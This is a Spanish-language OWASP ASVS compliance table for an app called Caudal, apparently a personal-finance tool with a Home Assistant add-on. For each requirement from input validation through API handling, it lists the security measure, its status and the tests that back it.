| 4.1.5 | Sí | Denegar por defecto y ante excepción | 5 | cumplido (fase 5: sin nivel por defecto y 500 genérico ante excepción; `tests/api/test_matrix.py::test_every_registered_route_declares_its_level`, `tests/api/test_security.py::test_unhandled_errors_are_a_generic_500_with_headers_and_no_detail`) |
| 4.2.1 | Sí | Hogar único con datos compartidos (D-07 a): no hay objetos de otro usuario; comprobación de nivel en cada ruta y de existencia/estado del objeto (p. ej. `import_batch` en `preview`); para `guest`, 403 idéntico tanto si el objeto existe como si no | 5 | cumplido (fase 5: `tests/api/test_matrix.py::test_ids_of_denied_routes_are_not_enumerable`) |
| 4.2.2 | Sí | CSRF (WEB-S1) | 5 | cumplido (fase 5: `tests/api/test_security.py::test_every_unsafe_route_needs_a_valid_csrf_token`, `::test_csrf_token_of_another_user_is_not_valid`, `::test_cross_site_post_is_refused_even_with_a_token`) |
| 4.3.1 | Parcial | **Desviación aceptada (D-02 rechazada)** en S: sin MFA para administración; compensaciones en AUT-S7. En I depende de que el usuario active MFA en HA (opcional en HA; se recomienda en la documentación para administradores) | 5 | desviación aceptada |
| 4.3.2 | Sí | Sin listado de directorios; `.git`, `pyproject.toml` y similares no servidos | 5 | cumplido (fase 5: estáticos solo de `app/web/static` con lista de extensiones, sin segmentos ocultos ni directorios; `tests/web/test_pages_core.py::test_static_assets_are_served_with_the_right_type`, `tests/api/test_review5_edge.py::test_static_path_with_a_nul_byte_is_a_404`) |
| 4.3.3 | Sí | S: reautenticación para cambios de usuarios y niveles; I: confirmación escrita (no hay reautenticación posible, ING-E3) | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_reauthentication_is_required_for_a_plus_r_routes`, `tests/api/test_ingress.py::test_typed_confirmation_is_required_in_ingress`) |

### V5 Validación, saneamiento y codificación

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 5.1.1 | Sí | Parámetros duplicados rechazados por los modelos | 5 | cumplido (fase 5: parámetros repetidos de consulta y de formulario se convierten en lista y los modelos estrictos los rechazan (`app/api/body.py`, `parse_query` y `read_body`); `tests/api/test_asvs_pass.py::test_repeated_query_and_body_parameters_are_refused`. Claves repetidas en un objeto JSON: gana la última (F5d-B2, baja)) |
| 5.1.2 | Sí | `extra="forbid"` | 3 | cumplido (fase 3: perfiles y `meta.yaml` con pydantic `extra="forbid"`, `strict=True`) |
| 5.1.3 | Sí | Validación positiva de toda entrada | 3 | cumplido (ver 1.5.3: todo cuerpo con pydantic `extra="forbid"`, identificadores con expresión cerrada (`tests/prices/test_validate.py::test_symbol_rejects_path_and_url_tricks`), fechas y números acotados, `tests/imports/test_manual.py`, `tests/api/test_review5_fixes.py`) |
| 5.1.4 | Sí | Tipos estrictos (Decimal, fechas, ISIN) | 1 | cumplido (`DecimalText`, CHECK de ISIN y divisa en `app/db/models.py`, `tests/prices/test_validate.py::test_isin_check_digit`; cuerpos con tipos estrictos de pydantic, `tests/api/test_asvs_close.py::test_unknown_and_malformed_fields_are_refused_by_the_server`; celdas de ficheros, `tests/imports/test_parse.py`) |
| 5.1.5 | Sí | `next` solo rutas internas | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_next_only_accepts_internal_known_routes`, `tests/web/test_auth_pages.py::test_login_page_after_setup_and_open_redirect_is_dropped`. F5-B11 abierto en `app.js`) |
| 5.2.1 | No | Sin editor HTML; las notas son texto plano | — | n/a |
| 5.2.2 | Sí | Normalización de texto importado (SUB-T6) | 3 | cumplido (fase 3: `values.clean_text`, `pp.reader.clean_text`) |
| 5.2.3 | No | Sin correo | — | n/a |
| 5.2.4 | Sí | Sin `eval`/fórmulas/HTMX `allowEval:false` | 1 | cumplido (htmx con `allowEval:false` en `base.html` y `auth_base.html`; ni `eval`, `exec`, `subprocess`, `pickle` ni `shell=True` en `app/` ni en el JS propio, `tests/api/test_asvs_close.py::test_no_dynamic_code_or_shell_in_the_application_and_htmx_eval_is_off`; fórmulas de ficheros tratadas como texto, `tests/imports/test_readers.py::test_csv_text_stays_text_even_when_formula_like`; JS propio sin APIs peligrosas, `tests/web/test_assets.py::test_own_scripts_have_no_dangerous_apis`) |
| 5.2.5 | Sí | Plantillas fijas; datos nunca como plantilla (Jinja2 ni `str.format`) | 5 | cumplido (fase 5: plantillas solo desde `FileSystemLoader` en `app/api/render.py`, sin `from_string`; `tests/web/test_data_templates_hygiene_pages.py::test_template_hygiene`) |
| 5.2.6 | Sí | SSRF: lista blanca (PRE-T1) | 2 | cumplido (lista blanca de dominios en código y solo `https` al puerto 443, sin redirecciones, `app/prices/http.py`; `tests/prices/test_http.py::test_host_must_belong_to_the_provider`, `::test_redirect_is_never_followed` y `::test_paths_are_constrained`; `tests/prices/test_service.py::test_every_request_goes_to_allowed_hosts_with_allowed_data`) |
| 5.2.7 | No | No se aceptan SVG | — | n/a |
| 5.2.8 | No | No se aceptan Markdown, CSS ni XSL de usuarios | — | n/a |
| 5.3.1 | Sí | Codificación por contexto (HTML, CSV, JSON) | 5 | cumplido (fase 5: HTML con autoescape, JSON con `tojson`, CSV con guarda; `tests/web/test_imports_pages.py::test_preview_texts_from_the_file_are_escaped`, `tests/api/test_review5_edge.py::test_csv_guard_looks_past_leading_whitespace_and_numbers_stay_numbers`) |
| 5.3.2 | Sí | UTF-8 extremo a extremo | 5 | cumplido (fase 5: `charset=utf-8` en las respuestas de `app/api/edge.py`, CSV con BOM; `tests/api/test_review5_edge.py::test_export_csv_has_a_bom_and_quotes_every_text_cell`, `::test_profile_upload_that_is_not_utf8_is_a_400`) |
| 5.3.3 | Sí | Autoescape | 5 | cumplido (fase 5: `select_autoescape(default=True)` en `app/api/render.py`; `tests/web/test_profiles_pages.py::test_the_yaml_of_a_profile_is_escaped`; sin `|safe` ni `autoescape false`, `tests/web/test_data_templates_hygiene_pages.py`) |
| 5.3.4 | Sí | ORM / parámetros | 1 | cumplido (fase 1: ORM y `caudal.no-sql-format`) |
| 5.3.5 | Sí | Sin SQL dinámico; si existe, lista blanca de columnas para ordenación | 5 | cumplido (fase 5: sin ordenación ni columnas elegidas por el usuario; solo ORM; semgrep `caudal.no-sql-format`) |
| 5.3.6 | Sí | `tojson` para JSON en HTML | 5 | cumplido (fase 5: datos de gráficos en `<script type="application/json">` con `tojson`; `tests/web/test_pages_core.py::test_summary_has_money_and_charts`, `tests/web/test_assets.py::test_templates_have_no_inline_style_script_or_handlers`) |
| 5.3.7 | No | Sin LDAP | — | n/a |
| 5.3.8 | Sí | Sin `subprocess`/shell (regla semgrep) | 1 | cumplido (fase 1: bandit y semgrep `p/python`) |
| 5.3.9 | Sí | Sin inclusión de ficheros por nombre del usuario | 3 | cumplido (fase 3: temporales por token; `ref` del catálogo solo como clave de índice) |
| 5.3.10 | Sí | Sin XPath con datos; resolución de referencias XStream propia y acotada | 1 | cumplido (fase 3: `app/imports/pp/refs.py`) |
| 5.4.1 | No | Python gestionado; sin código nativo propio | — | n/a |
| 5.4.2 | No | Ídem (sin `printf` nativo) | — | n/a |
| 5.4.3 | Sí | Rangos de importes, unidades y fechas (SUB-T5) | 1 | cumplido (importes y unidades con `parse_scaled`/`DecimalText` y límites de 40 caracteres y 10^30 en JSON, `tests/api/test_review5_fixes.py`; fechas entre 1900 y hoy más el margen de cada contexto, `tests/imports/test_manual.py` (`E_DATE_RANGE`) y `tests/imports/test_parse.py` (`E_DATE`)) |
| 5.5.1 | Sí | Sin objetos serializados del cliente; token CSRF firmado | 5 | cumplido (fase 5: CSRF HMAC sin estado; `tests/auth/test_units.py::test_csrf_tokens`, `tests/api/test_security.py::test_expired_csrf_token`) |
| 5.5.2 | Sí | defusedxml (SUB-T1) | 1 | cumplido (fase 3: `defusedxml` en XLSX y PP; ruff TID251) |
| 5.5.3 | Sí | `safe_load` sin alias; sin `pickle` | 3 | cumplido (fase 3: sin anclas, alias, etiquetas ni `<<`; sin `pickle`) |
| 5.5.4 | Sí | `JSON.parse`, nunca `eval` | 5 | cumplido (fase 5: `tests/web/test_assets.py::test_own_scripts_have_no_dangerous_apis` (sin `eval` ni `new Function`); HTMX con `allowEval:false` en `base.html`) |

### V6 Criptografía almacenada

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 6.1.1 | Sí | **Desviación aceptada (D-01)**: la BD no se cifra en la aplicación; la protección en reposo depende del cifrado de disco del anfitrión y de las copias cifradas de HA (§7.1, R-01) | 5 | desviación aceptada |
| 6.1.2 | No | Sin datos de salud | — | n/a |
| 6.1.3 | Sí | **Desviación aceptada (D-01)**, igual que 6.1.1; incluye descripciones de movimientos y claves de API (D-16) | 5 | desviación aceptada |
| 6.2.1 | Sí | Fallo seguro ante errores criptográficos (firma inválida → 403) | 5 | cumplido (fase 5: firma CSRF inválida o caducada → 403; `tests/auth/test_units.py::test_csrf_tokens`, `tests/api/test_security.py::test_expired_csrf_token`) |
| 6.2.2 | Sí | Solo `argon2-cffi`, `hmac`/`hashlib`, `secrets` y `ssl` de la biblioteca estándar (TLS propio opcional); sin `cryptography` propia (D-03 rechazada) | 5 | cumplido (fase 5: `argon2-cffi`, `hmac`, `hashlib`, `secrets`, `ssl` y `cryptography` solo para generar el certificado `self-signed` (`app/auth/tls.py`); sin criptografía propia) |
| 6.2.3 | No | D-03 rechazada: Caudal no cifra datos con cifrado simétrico propio | — | n/a |
| 6.2.4 | Sí | Algoritmo identificado en el formato (agilidad: versión en cabecera de exportación y prefijo `$argon2id$`) | 5 | cumplido (fase 5: formato PHC `$argon2id$` con `needs_rehash`; `tests/auth/test_units.py::test_hasher_is_peppered_argon2id_and_constant_shape`) |
| 6.2.5 | Sí | Sin ECB/CBC sin autenticar | 5 | cumplido (fase 5: sin cifrado simétrico propio (D-03); TLS con la lista Mozilla intermediate (solo AEAD), `tests/api/test_tls.py`) |
| 6.2.6 | Parcial | Sin cifrado propio; aplica a los nonces de CSP (aleatorios por respuesta) | 5 | cumplido (fase 5: nonce de CSP de 128 bits por respuesta, `app/api/security.py`; `tests/api/test_security.py::check_headers`) |
| 6.3.1 | Sí | `secrets` | 5 | cumplido (fase 5: `secrets` para sesiones, token de `/setup`, contraseñas iniciales y nonces; ver 3.2.2) |
| 6.3.2 | Sí | UUID4 con `uuid4()` (CSPRNG del SO) | 1 | cumplido (fase 1) |
| 6.4.1 | Parcial | Sin gestor de secretos externo: `secret.key` y claves de API de proveedores (D-16) en `/data` con `0600`, fuera de SQLite y de las exportaciones; en S, opción de pasar las claves por secreto de Docker; MQTT vía Supervisor. Desviación aceptada para una app local (§7.1) | 5 | desviación aceptada (fase 5: `secret.key`, `pepper.key` y `provider_keys.json` en `/data` con `0600`, fuera de SQLite y de la exportación; `tests/db/test_datadir.py`, `tests/api/test_flows.py::test_export_is_complete_safe_and_audited`; §7.1) |
| 6.4.2 | Parcial | La clave no sale del módulo de sesiones; sin HSM (aceptado) | 5 | cumplido (fase 5: las claves solo se leen en `app/api/services.py` y se pasan a CSRF y al hasher; sin HSM, aceptado) |

### V7 Gestión de errores y registro

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 7.1.1 | Sí | Sin credenciales ni tokens en logs | 1 | cumplido (fase 1: `tests/db/test_logging.py::test_free_text_and_sensitive_strings_are_never_emitted`, `tests/integration/test_sentinel_logs.py::test_sentinels_never_logged`) |
| 7.1.2 | Sí | Sin datos personales ni importes (LCE-I1) | 1 | cumplido (fase 1: test de centinelas, `hide_parameters`) |
| 7.1.3 | Sí | Eventos de seguridad en `audit_log` y en log: autenticación, rechazos de IP Ingress, CSRF, validación de ficheros/perfiles (solo códigos) | 5 | cumplido (fase 5: `audit_log` y log de `login.*`, `user.role_change` y conflictos de `admins`; denegaciones de la puerta Ingress, de CSRF y por nivel con `ACCESS_DENIED` y solo el motivo cerrado (`app/api/denials.py`; `app/api/edge.py:145`, `app/api/deps.py:64,70,89`), con límite de 10 líneas por motivo y minuto y línea de resumen; `tests/api/test_asvs_pass.py::test_denials_are_logged_by_reason_without_identity_or_path` (ambos modos) y `::test_denials_are_rate_limited_with_a_summary_line`. Los 403 que nacen en el dominio (`PermissionError`) no pasan por `DENIALS` (F5d-I1)) |
| 7.1.4 | Sí | Fecha UTC, nivel, id de correlación | 1 | cumplido (fase 1: `tests/db/test_logging.py::test_structure_and_correlation`) |
| 7.2.1 | S | Decisiones de autenticación registradas | 5 | cumplido (fase 5: `login.ok`/`login.fail` en `audit_log` y log con códigos; `tests/api/test_standalone.py::test_exponential_delay_never_a_permanent_lock`, `::test_audit_of_failures_has_no_names`) |
| 7.2.2 | Sí | Denegaciones de acceso registradas | 5 | cumplido (fase 5: ver 7.1.3; `app/api/denials.py`, mismos tests) |
| 7.3.1 | Sí | JSON con escape | 1 | cumplido (fase 1: `tests/db/test_logging.py::test_free_text_and_sensitive_strings_are_never_emitted`, que exige que cada línea sea JSON válido aunque el texto libre no lo sea) |
| 7.3.3 | Parcial | Nivel 2 y 3. Logs de stdout protegidos por HA/Docker (riesgo residual R-08). `audit_log` en `/data` con permisos `0600`, solo legible por `admin` desde la interfaz y sin ninguna ruta que lo modifique; solo la purga por retención lo borra | 5 | cumplido (fase 5: `/audit` solo `admin` y sin ruta que lo modifique, `tests/api/test_matrix.py`; el borrado total conserva la auditoría, `tests/api/test_flows.py::test_wipe_removes_the_financial_data_and_keeps_users_and_audit`; `caudal.db` `0600`, `tests/db/test_datadir.py`. Logs de stdout: R-08) |
| 7.3.4 | Sí | Hora del anfitrión (NTP), UTC en logs | 5 | cumplido (fase 1/5: UTC en `app/logging.py`, `tests/db/test_logging.py`; hora del anfitrión) |
| 7.4.1 | Sí | Mensaje genérico con id | 5 | cumplido (fase 5: `E_INTERNAL` con `cid`; `tests/api/test_security.py::test_unhandled_errors_are_a_generic_500_with_headers_and_no_detail`) |
| 7.4.2 | Sí | Manejo de excepciones consistente | 1 | cumplido (fase 5: errores cerrados `ApiError` y manejador común en `app/api/edge.py`; `tests/api/test_review5_edge.py`, `tests/api/test_flows.py::test_closed_code_mapping`) |
| 7.4.3 | Sí | Manejador global | 1 | cumplido (fase 5: manejador global en `app/api/edge.py`; mismo test que 7.4.1) |

### V8 Protección de datos

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 8.1.1 | Sí | `no-store` | 5 | cumplido (fase 5: `Cache-Control: no-store` en toda ruta GET; `tests/api/test_security.py::test_headers_on_every_get_route_and_identity`) |
| 8.1.2 | Sí | `/data/tmp` borrado; sin copias del original | 3 | cumplido (fase 5: borrado por importación (fase 3), caducidad diaria de vistas previas (`app/api/jobs.py`) y barrido de `/data/tmp` al arrancar, antes de servir (`app/api/app.py:114`, `TmpFiles.purge`); `tests/api/test_asvs_pass.py::test_leftover_temporary_files_are_purged_at_startup`) |
| 8.1.3 | Sí | Mínimos parámetros en peticiones | 5 | cumplido (fase 5: modelos de consulta con `extra="forbid"`, `app/api/body.py::parse_query`; `tests/api/test_security.py::test_bad_bodies_are_400_and_never_echo_input`) |
| 8.1.4 | Parcial | Límite de frecuencia en exportación y cálculo; alertas no aplican a uso doméstico | 5 | cumplido (fase 5: exportación 1 por minuto y retardos de inicio de sesión; `tests/api/test_flows.py::test_export_is_complete_safe_and_audited`; alertas no aplican) |
| 8.2.1 | Sí | Cabeceras anticaché | 5 | cumplido (fase 5: `no-store` y `Pragma: no-cache`; mismo test que 8.1.1) |
| 8.2.2 | Sí | Nada en `localStorage`/`sessionStorage` (`historyCacheSize:0`) | 5 | cumplido (fase 5: `tests/web/test_assets.py::test_own_scripts_have_no_dangerous_apis`, `tests/web/test_data_templates_hygiene_pages.py`; `historyCacheSize:0` en `base.html`, sin test propio) |
| 8.2.3 | S | `Clear-Site-Data` al cerrar sesión (no en Ingress) | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_logout_clears_the_session_and_the_site_data`; ausente en Ingress, `tests/api/test_security.py::check_headers`) |
| 8.3.1 | Sí | Datos en cuerpo, no en query | 5 | cumplido (fase 5: escrituras por `POST` con cuerpo; las consultas solo llevan ids, fechas y filtros validados (`parse_query`); `tests/api/test_security.py`) |
| 8.3.2 | Sí | `POST /export/data` y `POST /settings/wipe` (ambas `A+R`) | 5 | cumplido (fase 5: `tests/api/test_flows.py::test_export_is_complete_safe_and_audited`, `::test_wipe_removes_the_financial_data_and_keeps_users_and_audit`, `tests/api/test_standalone.py::test_reauthentication_is_required_for_a_plus_r_routes`) |
| 8.3.3 | Sí | Documentación de qué sale a la red (ISIN/ticker y, con proveedores de pago, la asociación a la cuenta del usuario) y de MQTT; consentimiento explícito al activar cada proveedor y MQTT (incluido que MQTT expone agregados a usuarios `guest`, MQT-I3) | 2/5 | cumplido (fase 5: proveedores con aviso y «entiendo» (fase 2); aviso de MQTT en `addon/DOCS.md` (`tests/packaging/test_addon.py::test_docs_and_checklist_exist_and_document_the_mqtt_warning`) y en Ajustes, junto al interruptor, que los usuarios de cualquier nivel, incluidos los `guest`, verán los valores (`app/web/templates/settings/index.html:57`, MQT-I3); `tests/web/test_pages_core.py::test_settings_mqtt_warns_that_every_home_assistant_user_sees_the_values` (en el modo sin MQTT se omite)) |
| 8.3.4 | Sí | Clasificación §1 | 0 | cumplido (documento: clasificación de datos en §1 y tratamiento en §4.11) |
| 8.3.5 | Sí | `audit_log` registra `export.data` sin datos sensibles en `detail` | 5 | cumplido (fase 5: `export.data` con solo el tamaño; `tests/api/test_flows.py::test_export_is_complete_safe_and_audited`) |
| 8.3.6 | No | No es viable sobrescribir memoria en Python; riesgo aceptado | — | n/a |
| 8.3.7 | No | D-01 y D-03: no hay datos que la aplicación deba cifrar; las exportaciones van en claro con las compensaciones de LCE-I3 (§7.1) | — | n/a (desviación registrada) |
| 8.3.8 | Parcial | Retención: `import_row` caduca a las 24 h, `audit_log` 730 días, sesiones purgadas; el usuario decide sobre sus datos | 5 | cumplido (fase 5: caducidad de vistas previas, purga de sesiones y retención de `audit_log` en la tarea diaria (`app/api/jobs.py:164-170`); `expire_previews` con su test y `tests/api/test_asvs_pass.py::test_expired_sessions_are_purged_and_old_audit_rows_are_dropped`) |

### V9 Comunicaciones

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 9.1.1 | S | `proxy`, `cert` o `self-signed`; `off` solo en loopback (sin tráfico de red). En I lo gestiona HA | 5 | cumplido (fase 5: `tests/api/test_tls.py`; en I lo gestiona HA) |
| 9.1.2 | S | `cert`/`self-signed`: suites de Mozilla "intermediate"; `proxy`: responsabilidad del proxy (documentado) | 5 | cumplido (fase 5: `MOZILLA_INTERMEDIATE` en `app/auth/tls.py`; `tests/api/test_tls.py::test_self_signed_creates_private_files_and_logs_the_fingerprint`) |
| 9.1.3 | S | TLS 1.2 y 1.3 | 5 | cumplido (fase 5: `enforce_min_tls_version` fija `minimum_version = TLSv1_2` en todo contexto que crea uvicorn (`app/auth/tls.py`, llamada en `app/__main__.py:46` cuando hay TLS); `tests/api/test_asvs_pass.py::test_tls_contexts_refuse_anything_older_than_1_2`. Con `proxy`, el TLS lo termina el proxy (documentación)) |
| 9.2.1 | Sí | Certificados verificados en salidas | 2 | cumplido (ver 1.9.2: `tests/prices/test_tls_egress.py`) |
| 9.2.2 | Parcial | Salidas HTTPS; Ingress→app y app→broker en red interna sin TLS (aceptado salvo que Supervisor ofrezca TLS) | 2/5 | cumplido (fase 2/5: salidas a proveedores por HTTPS; broker con TLS si Supervisor lo indica, `app/mqtt/paho_transport.py`, `tests/mqtt/test_service.py::test_parse_response_accepts_ip_hosts`; red interna sin TLS aceptada, R-09) |
| 9.2.3 | Sí | Conexiones externas autenticadas por certificado | 2 | cumplido (ver 1.9.2: sin certificado de confianza no hay conexión, `tests/prices/test_tls_egress.py::test_the_default_transport_refuses_an_untrusted_certificate`; el proveedor nunca recibe credenciales de la aplicación salvo la clave de API del usuario) |
| 9.2.4 | Parcial | Revocación según soporte de `httpx`/OpenSSL; aceptado | 2 | desviación aceptada (§7.1: `httpx`/OpenSSL no comprueban OCSP ni CRL por defecto; compensación: solo se envía un ISIN o ticker público, `tests/prices/test_service.py::test_every_request_goes_to_allowed_hosts_with_allowed_data`) |
| 9.2.5 | Sí | Fallos TLS en salidas registrados | 2 | cumplido (un fallo TLS o de red hacia un proveedor es el código cerrado `E_PROVIDER_NETWORK` y se registra como `W_PROVIDER_FAILED` con proveedor y código, sin URL ni texto de la excepción; `tests/prices/test_tls_egress.py::test_a_tls_failure_is_a_closed_code_and_the_url_is_not_logged`, `tests/prices/test_service.py::test_a_failed_download_is_logged_by_provider_and_closed_code`) |

### V10 Código malicioso

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 10.2.1 | Sí | Sin telemetría ni llamadas a casa; solo dominios de precios de la lista blanca | 2 | cumplido (sin telemetría ni llamadas a casa: la única salida es `app/prices/http.py` y la consulta literal a Supervisor; semgrep `caudal.http-only-in-prices` y `caudal.supervisor-only-literal`, `tests/semgrep/test_rules.py::test_app_is_clean`; JS y CSS vendorizados, sin CDN, `tests/web/test_assets.py::test_no_cdn_and_no_external_url_in_the_frontend`, CSP `connect-src 'self'`; `tests/prices/test_service.py::test_every_request_goes_to_allowed_hosts_with_allowed_data`) |
| 10.2.2 | Sí | Sin permisos de navegador innecesarios (Permissions-Policy); add-on sin permisos extra | 5 | cumplido (fase 5: `Permissions-Policy` en `tests/api/test_security.py`; add-on sin permisos extra, `tests/packaging/test_addon.py::test_access_and_isolation`) |
| 10.3.1 | Parcial | Sin autoactualización propia; actualizaciones por Supervisor/registro firmado | 6 | cumplido desde la 1.0.0 (las imágenes se publican en GHCR y las actualiza el Supervisor; digest y `SHA256SUMS` en cada release; firma `cosign` y atestación de procedencia en `release.yml`) |
| 10.3.2 | Sí | JS vendorizado con hash; sin CDN | 5 | cumplido (fase 5: SRI sha384 y hashes en `VENDOR.md`; `tests/web/test_assets.py::test_vendored_file_hash_matches_the_record_and_the_script_tag`, `tests/packaging/test_vendor.py`; sin CDN) |
| 10.3.3 | No | Sin subdominios propios | — | n/a |

### V11 Lógica de negocio

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 11.1.1 | Sí | Importación en pasos: subir → vista previa → confirmar; no se puede confirmar sin vista previa válida | 3 | cumplido (subir → vista previa → confirmar; sin vista previa en estado `preview` no hay confirmación, `tests/imports/test_service_resolve.py::test_states_and_confirmation_binding`; las vistas previas caducan a las 24 h, `::test_previews_expire_after_24_hours`) |
| 11.1.2 | Parcial | Aplicable al inicio de sesión (retardos) | 5 | cumplido (fase 5: ver 2.2.1) |
| 11.1.3 | Sí | Límites de ficheros, filas, importaciones simultáneas | 3 | cumplido (límites de tamaño, filas, columnas, celdas, hojas y descompresión en `app/imports/types.py::Limits`, `tests/imports/test_readers.py::test_csv_limits`, `tests/imports/test_tmpfiles.py::test_limit_is_enforced_while_writing_and_leaves_nothing`; un lector a la vez, `tests/imports/test_sandbox.py::test_only_one_reader_at_a_time`) |
| 11.1.4 | Sí | Antiautomatización en login, subidas y exportaciones | 5 | cumplido (fase 5: retardos de inicio de sesión (2.2.1), una importación a la vez (fase 3) y exportación 1 por minuto, `tests/api/test_flows.py::test_export_is_complete_safe_and_audited`) |
| 11.1.5 | Sí | Conciliación, deduplicación, tolerancias, plausibilidad de precios | 4 | cumplido (conciliación con tolerancias y estados, `tests/imports/test_reconciliation.py::test_tolerances_and_statuses`; deduplicación, `tests/imports/test_service_resolve.py::test_two_previews_of_the_same_file_commit_once`; plausibilidad de precios y divisiones, `tests/prices/test_validate.py::test_check_price_rejects`, `tests/prices/test_split_review.py`) |
| 11.1.6 | Sí | Confirmación ligada a `batch_id` y `file_sha256`, en una transacción; una importación a la vez | 3 | cumplido (`commit` exige `batch_id` en estado `preview` y, si se indica, `file_sha256` (`E_FILE_HASH_MISMATCH`), en una transacción; `tests/imports/test_service_resolve.py::test_states_and_confirmation_binding`, `::test_two_previews_of_the_same_file_commit_once`, `tests/imports/test_review_phase4.py::test_two_simultaneous_openings_write_one`) |
| 11.1.7 | Parcial | Aviso de anomalías (saltos de precio, conciliación fallida) | 4 | cumplido (saltos de precio que la división no explica quedan marcados para revisión, `tests/prices/test_split_review.py::test_a_jump_the_factor_does_not_explain_is_still_flagged`; diferencias de conciliación detectadas y avisadas en la portada, `tests/imports/test_reconciliation.py::test_injected_errors_are_detected`, `tests/e2e/test_flows.py`) |
| 11.1.8 | Parcial | Avisos en la interfaz (y sensor MQTT opcional) | 5 | cumplido (fase 5: avisos en la portada (precios, conciliaciones), intentos fallidos y promociones a `admin`; `tests/e2e/test_flows.py`, `tests/api/test_review5_auth.py::test_promoting_to_admin_leaves_a_notice_for_the_other_admins_until_dismissed`) |

### V12 Ficheros y recursos

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 12.1.1 | Sí | Límite de tamaño en streaming | 3 | cumplido (límite aplicado mientras se escribe, sin dejar restos, `tests/imports/test_tmpfiles.py::test_limit_is_enforced_while_writing_and_leaves_nothing` y `::test_async_write_and_limit`; el cuerpo de la subida se lee con límite, `app/api/body.py::read_upload`) |
| 12.1.2 | Sí | Comprobación ZIP (SUB-D1) | 3 | cumplido (fase 3: `readers/xlsx.py`) |
| 12.1.3 | Sí | Un fichero por importación; cuota de `/data/tmp` | 3 | cumplido (un fichero por importación; el temporal se borra al terminar la vista previa o al fallar, `tests/imports/test_tmpfiles.py::test_scoped_deletes_on_success_and_on_error`; sin cuota propia de `/data/tmp`: un solo lector a la vez (`E_READER_BUSY`) y límite por fichero acotan su uso a un fichero en curso, y `purge` elimina los restos al arrancar, `tests/imports/test_tmpfiles.py::test_purge_removes_leftovers_and_respects_age`) |
| 12.2.1 | Sí | Tipo por contenido (SUB-S1) | 3 | cumplido (fase 3: tipo por contenido en `readers/sniff.py`, ReDoS de SUB-D5 corregido; `tests/imports/test_readers.py::test_sniff_by_content_ignores_names` y `::test_fake_extension_is_irrelevant_and_wrong_reader_fails_cleanly`) |
| 12.3.1 | Sí | Nombre original nunca como ruta | 3 | cumplido (fase 3: `tmpfiles.py`; nombre saneado solo como texto) |
| 12.3.2 | Sí | Ídem | 3 | cumplido (fase 3) |
| 12.3.3 | Sí | Ningún dato del fichero o perfil produce una petición de red | 3 | cumplido (ningún dato de fichero o perfil llega a una petición de red: solo `app/prices/http.py` abre conexiones, con hosts declarados por el código de cada proveedor; semgrep `caudal.http-only-in-prices` y `caudal.no-dynamic-provider`, `tests/semgrep/test_rules.py`; los perfiles no admiten URL, `tests/imports/test_profile.py`) |
| 12.3.4 | Sí | Descargas con nombre fijo y `Content-Disposition` | 5 | cumplido (fase 5: `attachment` con nombre generado por el servidor; `tests/api/test_flows.py::test_export_is_complete_safe_and_audited`) |
| 12.3.5 | Sí | Sin llamadas al sistema con metadatos | 3 | cumplido (sin llamadas al sistema: ni `subprocess`, ni `os.system`, ni `shell=True` en `app/`; el único proceso hijo es el lector aislado de `multiprocessing` con argumentos fijos, `app/imports/sandbox.py`; `tests/api/test_asvs_close.py::test_no_dynamic_code_or_shell_in_the_application_and_htmx_eval_is_off`; bandit en el CI) |
| 12.3.6 | Sí | Sin código de fuentes no confiables | 5 | cumplido (fase 2/3/5: perfiles como datos YAML validados; proveedores en registro estático, semgrep `caudal.no-dynamic-provider`; JS solo propio o vendorizado con SRI, 10.3.2) |
| 12.4.1 | Sí | `/data/tmp` fuera de rutas servidas, `0600` | 3 | cumplido (`/data/tmp` fuera de las rutas servidas, `0700`, ficheros `0600` con nombre aleatorio, `tests/imports/test_tmpfiles.py::test_write_streams_with_random_name_mode_and_hash`, `tests/db/test_datadir.py::test_modes`; `tests/api/test_asvs_close.py::test_files_in_data_are_never_served_by_the_static_route`) |
| 12.4.2 | No | Sin antivirus: los ficheros no se ejecutan ni se sirven, se parsean en proceso aislado; aceptado | — | n/a |
| 12.5.1 | Sí | Solo estáticos propios de una lista | 5 | cumplido (fase 5: ver 4.3.2) |
| 12.5.2 | Sí | Subidos nunca servidos | 3 | cumplido (ver 1.12.2: `tests/api/test_asvs_close.py::test_files_in_data_are_never_served_by_the_static_route`) |
| 12.6.1 | Sí | Lista blanca de salidas en código (PRE-T1), registro estático de proveedores (PRE-E2), identificadores intermedios validados (PRE-T4), más la única excepción cerrada a Supervisor (SUP-1) | 2 | cumplido (lista blanca en `app/prices/registry.py` y `app/prices/http.py` (`tests/prices/test_http.py::test_host_must_belong_to_the_provider`), registro estático de proveedores (semgrep `caudal.no-dynamic-provider`), identificadores validados (`tests/prices/test_validate.py::test_symbol_rejects_path_and_url_tricks`) y la excepción cerrada a Supervisor, `tests/mqtt/test_service.py::test_supervisor_query_is_the_exact_literal_request`) |

### V13 API y servicios web

Caudal expone endpoints HTML/HTMX y JSON internos para la propia interfaz; no hay API pública.

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 13.1.1 | Sí | Mismo parser y codificación (FastAPI/pydantic) | 5 | cumplido (fase 5: `app/api/body.py` con modelos pydantic estrictos para JSON y formulario; `tests/api/test_security.py::test_bad_bodies_are_400_and_never_echo_input`) |
| 13.1.3 | Sí | Sin secretos en URL | 5 | cumplido (fase 5: ver 3.1.1) |
| 13.1.4 | Sí | Autorización en ruta y en recurso | 5 | cumplido (fase 5: ver 4.1.1 y 4.2.1) |
| 13.1.5 | Sí | Rechazo de `Content-Type` inesperado | 5 | cumplido (fase 5: `app/api/body.py:90` responde `415 E_BODY_TYPE` a otro `Content-Type` con cuerpo; `tests/api/test_asvs_pass.py::test_an_unexpected_content_type_is_a_415`) |
